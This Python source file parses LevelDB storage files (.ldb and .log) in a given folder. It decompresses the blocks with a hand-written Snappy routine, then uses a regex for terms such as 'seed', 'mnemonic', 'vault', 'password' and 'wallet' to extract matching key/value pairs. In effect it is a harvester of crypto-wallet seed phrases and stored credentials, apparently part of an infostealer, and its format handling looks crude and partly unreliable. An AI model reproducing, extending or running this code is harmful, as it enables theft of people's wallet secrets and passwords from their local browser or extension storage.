# leveldb_parser.py
import os, re

def _read_varint(data: bytes, pos: int):
    result = 0
    shift = 0
    while pos < len(data):
        b = data[pos]
        pos += 1
        result |= (b & 0x7F) << shift
        if not (b & 0x80):
            break
        shift += 7
        if shift > 35:
            break
    return result, pos

def _snappy_decompress(data: bytes) -> bytes:
    try:
        out = bytearray()
        pos = 0
        length, pos = _read_varint(data, pos)
        while pos < len(data):
            tag = data[pos]
            pos += 1
            t = tag & 0x03
            if t == 0:
                ln = tag >> 2
                if ln < 60:
                    ln += 1
                else:
                    extra = ln - 59
                    ln = int.from_bytes(data[pos:pos + extra], "little") + 1
                    pos += extra
                out += data[pos:pos + ln]
                pos += ln
            else:
                if t == 1:
                    off = ((tag >> 2) & 0x07) << 8 | data[pos]
                    pos += 1
                    ln = ((tag >> 5) << 2) + 4
                elif t == 2:
                    off = int.from_bytes(data[pos:pos + 2], "little")
                    pos += 2
                    ln = (tag >> 2) + 1
                else:
                    off = int.from_bytes(data[pos:pos + 4], "little")
                    pos += 4
                    ln = (tag >> 2) + 1
                if off == 0 or off > len(out):
                    break
                for _ in range(ln):
                    out.append(out[-off])
        return bytes(out)
    except Exception:
        return data

def _maybe_snappy(block: bytes) -> bytes:
    if len(block) < 2:
        return block
    try:
        length, pos = _read_varint(block, 0)
        if pos < len(block) and 0 < length < len(block) * 8:
            return _snappy_decompress(block)
    except Exception:
        pass
    return block

def parse_block(block: bytes, out: dict, prev_key: bytes = b""):
    pos = 0
    n = len(block)
    while pos < n:
        shared, pos = _read_varint(block, pos)
        non_shared, pos = _read_varint(block, pos)
        vlen, pos = _read_varint(block, pos)
        if pos + non_shared + vlen > n:
            break
        key_delta = block[pos:pos + non_shared]
        pos += non_shared
        val = block[pos:pos + vlen]
        pos += vlen
        key = prev_key[:shared] + key_delta
        prev_key = key
        try:
            ks = key.decode("utf-8", errors="ignore")
            vs = val.decode("utf-8", errors="ignore")
            if ks:
                out[ks] = vs if vs else val.hex()
        except Exception:
            pass
    return prev_key

def parse_leveldb(root: str) -> dict:
    out = {}
    if not os.path.isdir(root):
        return out
    for fn in os.listdir(root):
        low = fn.lower()
        if low.endswith((".ldb", ".log")):
            fp = os.path.join(root, fn)
            try:
                data = open(fp, "rb").read()
            except Exception:
                continue
            # блоки по 4KB + 5 байт trailer
            i = 0
            prev = b""
            while i < len(data):
                block_end = min(i + 4096, len(data))
                block = data[i:block_end]
                if len(block) > 5:
                    block = block[:-5]  # trailer
                block = _maybe_snappy(block)
                prev = parse_block(block, out, prev)
                i = block_end
    return out

SECRET_KEYS = re.compile(
    r"\b(seed|mnemonic|private|vault|password|pass|secret|token|address|wallet|phrase)\b",
    re.I
)

def extract_secrets(parsed: dict) -> list:
    hits = []
    for k, v in parsed.items():
        if SECRET_KEYS.search(k):
            hits.append({"key": k, "value": v})
    return hits
